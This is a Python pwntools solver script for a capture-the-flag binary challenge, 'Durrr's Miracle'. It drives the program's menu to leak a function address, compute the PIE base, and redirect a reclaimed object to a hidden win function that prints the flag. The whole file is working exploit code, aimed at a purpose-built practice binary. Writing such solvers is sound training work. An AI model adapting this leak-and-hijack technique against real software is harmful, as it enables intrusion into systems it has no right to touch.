#!/usr/bin/env python3
from __future__ import annotations

import argparse
import re
from pathlib import Path

from pwn import context, process, remote


ROOT = Path(__file__).resolve().parent
DEFAULT_BINARY = ROOT / "durr_miracle"

MINOR_ELIXIR_OFFSET = 0x3A70
FORBIDDEN_RITE_OFFSET = 0x38D2


def parse_int(value: str) -> int:
    return int(value, 0)


def menu(io, choice: int) -> None:
    io.sendlineafter(b"> ", str(choice).encode())


def buy(io, shop_choice: int) -> None:
    menu(io, 2)
    menu(io, shop_choice)


def prepare_equipment(io, name: bytes, echo_index: int, sigil: int) -> None:
    menu(io, 4)
    menu(io, 1)
    io.sendlineafter(b"Relic name to etch: ", name)
    io.sendlineafter(b"Satchel echo index to mirror (0-7): ", str(echo_index).encode())
    io.sendlineafter(b"Binding sigil as hex address: ", hex(sigil).encode())


def bind_prepared_equipment(io) -> None:
    menu(io, 4)
    menu(io, 2)


def read_equipment_listing(io) -> bytes:
    menu(io, 4)
    return io.recvuntil(b"\n1. Prepare a relic for the next bulk binding", timeout=3)


def cleanse_equipment(io) -> None:
    io.sendlineafter(b"> ", b"3")


def leak_minor_elixir(io) -> int:
    prepare_equipment(io, b"Minor Elixir", 0, 0)
    bind_prepared_equipment(io)

    listing = read_equipment_listing(io)
    match = re.search(rb"Minor Elixir\s*/ sigil 0x([0-9a-fA-F]+)", listing)
    if not match:
        raise RuntimeError(f"could not parse Minor Elixir leak:\n{listing!r}")

    leaked = int(match.group(1), 16)
    cleanse_equipment(io)
    return leaked


def setup_satchel(io) -> None:
    buy(io, 3)
    for _ in range(7):
        buy(io, 1)


def trigger_reclaim(io, target: int) -> bytes:
    prepare_equipment(io, b"Black Crown", 0, target)

    menu(io, 3)
    menu(io, 2)
    io.sendlineafter(b"Relic index: ", b"0")

    buy(io, 4)

    return io.recvuntil(b"================== Main Omen ==================", timeout=3)


def exploit(io, minor_offset: int, forbidden_offset: int) -> bytes:
    leaked_minor = leak_minor_elixir(io)
    base = leaked_minor - minor_offset
    target = base + forbidden_offset

    print(f"minor_elixir leak: 0x{leaked_minor:x}")
    print(f"PIE base:          0x{base:x}")
    print(f"forbidden_rite:    0x{target:x}")

    setup_satchel(io)
    data = trigger_reclaim(io, target)

    match = re.search(rb"[A-Za-z0-9_]{1,64}\{[^}\n]+\}", data)
    if match:
        print(match.group(0).decode())
    else:
        print(data.decode(errors="replace"))
    return data


def main() -> None:
    parser = argparse.ArgumentParser(description="PIE solver for Durrr's Miracle")
    parser.add_argument("--binary", default=str(DEFAULT_BINARY), help="local stripped challenge binary")
    parser.add_argument("--remote", nargs=2, metavar=("HOST", "PORT"), help="connect to remote service")
    parser.add_argument("--minor-offset", type=parse_int, default=MINOR_ELIXIR_OFFSET)
    parser.add_argument("--forbidden-offset", type=parse_int, default=FORBIDDEN_RITE_OFFSET)
    parser.add_argument("--debug", action="store_true", help="enable pwntools debug logging")
    args = parser.parse_args()

    context.log_level = "debug" if args.debug else "error"

    if args.remote:
        host, port = args.remote
        io = remote(host, int(port))
    else:
        io = process([args.binary])

    try:
        exploit(io, args.minor_offset, args.forbidden_offset)
    finally:
        io.close()


if __name__ == "__main__":
    main()
